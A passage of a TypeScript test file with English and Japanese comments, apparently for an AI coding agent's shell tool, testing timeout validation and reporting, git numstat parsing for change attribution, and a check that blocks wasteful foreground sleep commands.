        shellResult({ exitCode: null, aborted: true, ...result }),
      );
      return promise;
    };

    it('should validate timeout parameter correctly', async () => {
      // 【補足】JSON Schema による検証結果のメッセージ（params/timeout must be ...）を、値ごとに確認する表。
      for (const [timeout, error] of [
        [5000, null], // Valid timeout （正しいタイムアウト）
        [500, null], // Valid small timeout （正しい小さなタイムアウト）
        [0, 'params/timeout must be >= 1'], // Zero timeout （0 のタイムアウト）
        [-1000, 'params/timeout must be >= 1'], // Negative timeout （負のタイムアウト）
        [700000, 'params/timeout must be <= 600000'], // Timeout too large （大きすぎるタイムアウト）
        [5000.5, 'params/timeout must be integer'], // Non-integer timeout （整数でないタイムアウト）
        // Non-number timeout (schema validation catches this first)
        // 日本語: 数値でないタイムアウト（スキーマ検証が先にこれを検出する）
        ['invalid' as unknown as number, 'params/timeout must be integer'],
      ] as Array<[number, string | null]>) {
        const act = () => build('echo test', { timeout });
        if (error === null) expect(act).not.toThrow();
        else expect(act).toThrow(error);
      }
    });

    it('should include timeout in description for foreground commands', async () => {
      const invocation = build('npm test', { timeout: 30000 });

      expect(invocation.getDescription()).toBe('npm test [timeout: 30000ms]');
    });

    it('should not include timeout in description for background commands', async () => {
      const invocation = build('npm start', {
        is_background: true,
        timeout: 30000,
      });

      expect(invocation.getDescription()).toBe('npm start [background]');
    });

    // 【補足】タイムアウト指定時は、ユーザーの中断シグナルとタイムアウトを合成した別のシグナル（AbortSignal.any）がサービスに渡ることを確認。
    it('should create combined signal with timeout for foreground execution', async () => {
      const mockAbortSignal = new AbortController().signal;
      const promise = build('sleep 1', { timeout: 5000 }).execute(
        mockAbortSignal,
      );
      resolveExecutionPromise(shellResult());
      await promise;

      // 日本語: ShellExecutionService が合成シグナルで呼ばれたことを確認する
      // Verify that ShellExecutionService was called with a combined signal
      expectSpawned(expect.any(String));

      // 日本語: 渡されたシグナルは元のシグナルとは別物であるはず
      // The signal passed should be different from the original signal
      const calledSignal = mockShellExecutionService.mock.calls[0][3];
      expect(calledSignal).not.toBe(mockAbortSignal);
    });

    // 【補足】タイムアウトが先に起き、その後ユーザーがキャンセルした場合は、タイムアウトとして報告することを確認。
    it('keeps the first timeout after a later user cancellation', async () => {
      const userAbortController = new AbortController();
      stubAbortSignal(fakeSignal(false), timedOutSignal());

      const result = await runTimed(
        { output: 'partial output' },
        {
          signal: userAbortController.signal,
          beforeSettle: () => userAbortController.abort(),
        },
      );

      expectText(result.llmContent, [
        'Command timed out after 5000ms',
        'Below is the output before it timed out',
      ]);
      expect(shellResultText(result.returnDisplay)).toContain(TIMED_OUT);
      expect(result.returnDisplay).toMatchObject({
        type: 'shell_result',
        output: 'partial output',
        outcome: 'timed_out',
        error: expect.stringContaining('timed out'),
      });
      expect(shellResultText(result.returnDisplay)).toContain('partial output');
      expect(result.error).toEqual({
        message: TIMED_OUT,
        type: ToolErrorType.EXECUTION_TIMEOUT,
      });
      // 日本語: タイムアウトはツールエラーとして報告され、返却された中断（interruption）としては決して扱わない。
      // A timeout is reported as a tool error, never as a returned interruption.
      expect(result.interruptedBeforeCompletion).toBeUndefined();
    });

    it('returns a structured timeout when the command produced no output', async () => {
      stubAbortSignal(timedOutSignal());

      const result = await runTimed({});

      expect(result.llmContent).toContain(
        'There was no output before it timed out.',
      );
      expect(shellResultText(result.returnDisplay)).toContain(
        'There was no output before it timed out.',
      );
      expect(result.error?.type).toBe(ToolErrorType.EXECUTION_TIMEOUT);
    });

    // 【補足】切り詰められた長い出力の詳細は llmContent や表示には載せるが、error.message（運用上の要約）には混ぜないことを確認。
    it('keeps truncated timeout detail out of the operational error summary', async () => {
      await spyTruncation({
        content:
          'Tool output was too large and has been truncated.\n' +
          'Full output saved to: /tmp/tool-output.txt',
        outputFile: '/tmp/tool-output.txt',
      });
      stubAbortSignal(timedOutSignal());

      const result = await runTimed({ output: 'x'.repeat(40_000) });

      expect(result.llmContent).toContain('/tmp/tool-output.txt');
      expect(shellResultText(result.returnDisplay)).toContain(
        '/tmp/tool-output.txt',
      );
      expect(result.error).toEqual({
        message: TIMED_OUT,
        type: ToolErrorType.EXECUTION_TIMEOUT,
      });
    });

    // 【補足】ユーザーキャンセルが先に起き、その後タイムアウトした場合は、キャンセルとして報告しエラーにしないことを確認。
    it('keeps the first user cancellation after a later timeout', async () => {
      const userAbortController = new AbortController();
      stubAbortSignal(
        { aborted: true },
        fakeSignal(true, new DOMException('cancelled', 'AbortError')),
      );

      const result = await runTimed(
        {},
        {
          signal: userAbortController.signal,
          beforeSettle: () => userAbortController.abort(),
        },
      );
      expect(result.llmContent).toContain('cancelled by user');
      expect(result.error).toBeUndefined();
    });

    it('should use default timeout behavior when timeout is not specified', async () => {
      const promise = build('echo test').execute(new AbortController().signal);
      resolveExecutionPromise(shellResult({ output: 'test' }));
      await promise;

      // 日本語: タイムアウト未指定時も、既定のタイムアウト付きの合成シグナルを作るはず
      // Should create a combined signal with the default timeout when no timeout is specified
      expectSpawned(expect.any(String));
    });
  });
});

// 【補足】parseNumstat（shell.ts）は `git diff --numstat` の出力を「ファイルパス → 変更量の概算」の Map に変換する。
// コミット帰属（どのファイルを AI がどれだけ変更したか）の計算に使われる。
describe('parseNumstat', () => {
  it('parses text-diff entries as (additions + deletions) * 40', () => {
    // 日本語: 形式: "<追加行数>\t<削除行数>\t<パス>"
    // Format: "<adds>\t<dels>\t<path>"
    const out = '2\t3\tsrc/main.ts';
    expect(parseNumstat(out).get('src/main.ts')).toBe(200);
  });

  it('uses a fixed fallback for binary entries (- - path)', () => {
    const out = ['-\t-\tassets/logo.png', '5\t0\tsrc/main.ts'].join('\n');
    const sizes = parseNumstat(out);
    //
    // 日本語
    // バイナリファイルも Map に入れるので、帰属計算で diffSize=0 として落とされない。正確なサイズは重要ではなく、
    // 定数が 0 より大きければよい。
    // Binary file still lands in the map so attribution doesn't drop
    // it via diffSize=0; exact size doesn't matter, the constant just
    // needs to be > 0.
    expect(sizes.get('assets/logo.png')).toBeGreaterThan(0);
    expect(sizes.get('src/main.ts')).toBe(200);
  });

  // 【補足】リネーム表記（{old => new} や a => b）は新しいパスに正規化されることを確認。
  it('normalizes brace rename notation to the new path', () => {
    const out = '3\t1\tsrc/{old => new}/file.ts';
    expect([...parseNumstat(out).keys()]).toEqual(['src/new/file.ts']);
  });

  it('normalizes bare cross-directory rename to the new path', () => {
    const out = '1\t1\told/dir/file.ts => new/dir/file.ts';
    expect([...parseNumstat(out).keys()]).toEqual(['new/dir/file.ts']);
  });

  it('ignores malformed lines instead of crashing', () => {
    const out = [
      '',
      'garbage line',
      '5\t2\tsrc/ok.ts',
      'a\tb\tsrc/bad.ts',
    ].join('\n');
    const sizes = parseNumstat(out);
    expect([...sizes.keys()]).toEqual(['src/ok.ts']);
  });
});

// 【補足】detectBlockedSleepPattern（shell.ts）は、フォアグラウンドでの無駄な sleep（2 秒以上）を検出し、
// ブロック理由の文字列（許可なら null）を返す。build() のパラメータ検証から呼ばれる。
// 表の各行は「シナリオ名, [コマンド, 期待値] の配列」。パイプ・バックグラウンド・先頭以外の sleep は許可される。
describe('detectBlockedSleepPattern', () => {
  const STANDALONE_5 = 'standalone sleep 5';
  const THEN_ECHO_OK = 'sleep 5 followed by: echo ok';
  it.each<[string, Array<[command: string, expected: string | null]>]>([
    [
      'blocks standalone sleep >= 2s',
      [
        ['sleep 5', STANDALONE_5],
        ['sleep 10', 'standalone sleep 10'],
        ['sleep 2.5', 'standalone sleep 2.5'],
        ['sleep 2s', 'standalone sleep 2s'],
        ['sleep 2000ms', 'standalone sleep 2000ms'],
        ['sleep 3m', 'standalone sleep 3m'],
      ],
    ],
    [
      'blocks sleep followed by another command',
      [
        [
          'sleep 5 && curl http://localhost',
          'sleep 5 followed by: curl http://localhost',
        ],
        ['sleep 3; echo done', 'sleep 3 followed by: echo done'],
        ['sleep 2.5 || echo done', 'sleep 2.5 followed by: echo done'],
        ['sleep 2s\necho done', 'sleep 2s followed by: echo done'],
      ],
    ],
    [
      'allows sleep < 2s',
      [
        ['sleep 1', null],
        ['sleep 0', null],
      ],
    ],
    [
      'allows sleep durations below 2 seconds',
      [
        ['sleep 0.5', null],
        ['sleep 1.5', null],
        ['sleep 1500ms', null],
      ],
    ],
    ['allows sleep not as first subcommand', [['echo hello && sleep 5', null]]],
    [
      'allows non-sleep commands',
      [
        ['cat file.txt', null],
        ['npm run dev', null],
      ],
    ],
    [
      'allows sleep in pipelines',
      [
        ['sleep 5 | cat', null],
        ['sleep 10 | while read line; do echo $line; done', null],
      ],
    ],
    [
      'allows backgrounded sleep (bare &)',
      [
        ['sleep 5 & echo done', null],
        ['sleep 10 & wait', null],
      ],
    ],
    ['returns null for empty command', [['', null]]],
    // 日本語: シェルは末尾のコメントを無視するので、明示的な intentional-sleep のエスケープハッチを使わない限り、
    // これらは単独のフォアグラウンド sleep と同等。
    // Shell ignores trailing comments, so these are equivalent to
    // standalone foreground sleeps unless they use the explicit
    // intentional-sleep escape hatch.
    [
      'blocks sleep followed by a top-level shell comment',
      [
        ['sleep 5 # wait', STANDALONE_5],
        ['sleep 5  #wait', STANDALONE_5],
        ['sleep 2s   # comment', 'standalone sleep 2s'],
        ['sleep 5 && echo ok # trailing', THEN_ECHO_OK],
      ],
    ],
    [
      'allows standalone sleep with an intentional sleep comment',
      [
        ['sleep 5 # intentional-sleep: wait for MCP rate limit reset', null],
        ['sleep 2s # intentional-sleep: deliberate rate limit backoff', null],
        ['sleep 10m # intentional-sleep: wait for MCP rate limit reset', null],
      ],
    ],
    [
      'requires a meaningful intentional sleep reason',
      [
        ['sleep 5 # intentional-sleep:', STANDALONE_5],
        ['sleep 5 # intentional-sleep: wait', STANDALONE_5],
        ['sleep 5 # intentional-sleep: 1234567', STANDALONE_5],
        ['sleep 5 # intentional-sleep: 12345678', null],
      ],
    ],
    [
      'blocks intentional sleep comments above the duration cap',
      [
        [
          'sleep 601s # intentional-sleep: wait for MCP rate limit reset',
          'standalone sleep 601s',
        ],
      ],
    ],
    [
      'does not allow intentional sleep comments on leading sleep chains',
      [
        [
          'sleep 5 && echo ok # intentional-sleep: wait for rate limit reset',
          THEN_ECHO_OK,
        ],
      ],
    ],
    [
      'does not allow intentional sleep comments to hide newline commands',
      [
        [
          'sleep 5 # intentional-sleep: wait for rate limit reset\necho ok',
          THEN_ECHO_OK,
        ],
      ],
    ],
    [
      'preserves commands after a shell comment newline',
      [['sleep 5 # wait\necho ok', THEN_ECHO_OK]],
    ],
    // 日本語: 単一引用符内の `#` は文字どおりなので、後続はコメントではなく、既存の区切り判定ロジックがそのまま扱う（期待値は null）。
    // `#` inside single quotes is literal, so the suffix is not a comment
    // and the existing separator logic still rejects it.
    [
      'does not treat in-quoted `#` as a comment',
      [["sleep 5 'arg # not a comment'", null]],
    ],
    // 日本語: これはシェル検証の呼び出し箇所を再現している: フォアグラウンド sleep のガードは `stripShellWrapper(params.command)` に対して
    // 実行されるので、`bash -c` やその仲間のラッパーで `-c` スクリプト内に sleep を隠してもブロックを回避できない。
    // 包まれた 2 秒未満の sleep は引き続き許可される。
    // This mirrors the shell validator call site: the foreground sleep
    // guard runs on `stripShellWrapper(params.command)`, so `bash -c` and
    // sibling wrappers cannot route around the block by hiding the sleep
    // inside a `-c` script. A wrapped sleep < 2s is still allowed.
    [
      'blocks wrapped foreground sleep when paired with stripShellWrapper',
      [
        [stripShellWrapper("bash -c 'sleep 5'"), STANDALONE_5],
        [stripShellWrapper("sh -c 'sleep 10'"), 'standalone sleep 10'],
        [stripShellWrapper("zsh -c 'sleep 2s'"), 'standalone sleep 2s'],
        [
          stripShellWrapper("bash -c 'sleep 5 && curl http://localhost'"),
          'sleep 5 followed by: curl http://localhost',
        ],
        [stripShellWrapper("bash -c 'sleep 1'"), null],
      ],
    ],
  ])('%s', (_title, cases) => {
    for (const [command, expected] of cases) {
      expect(detectBlockedSleepPattern(command)).toBe(expected);
    }
  });
});
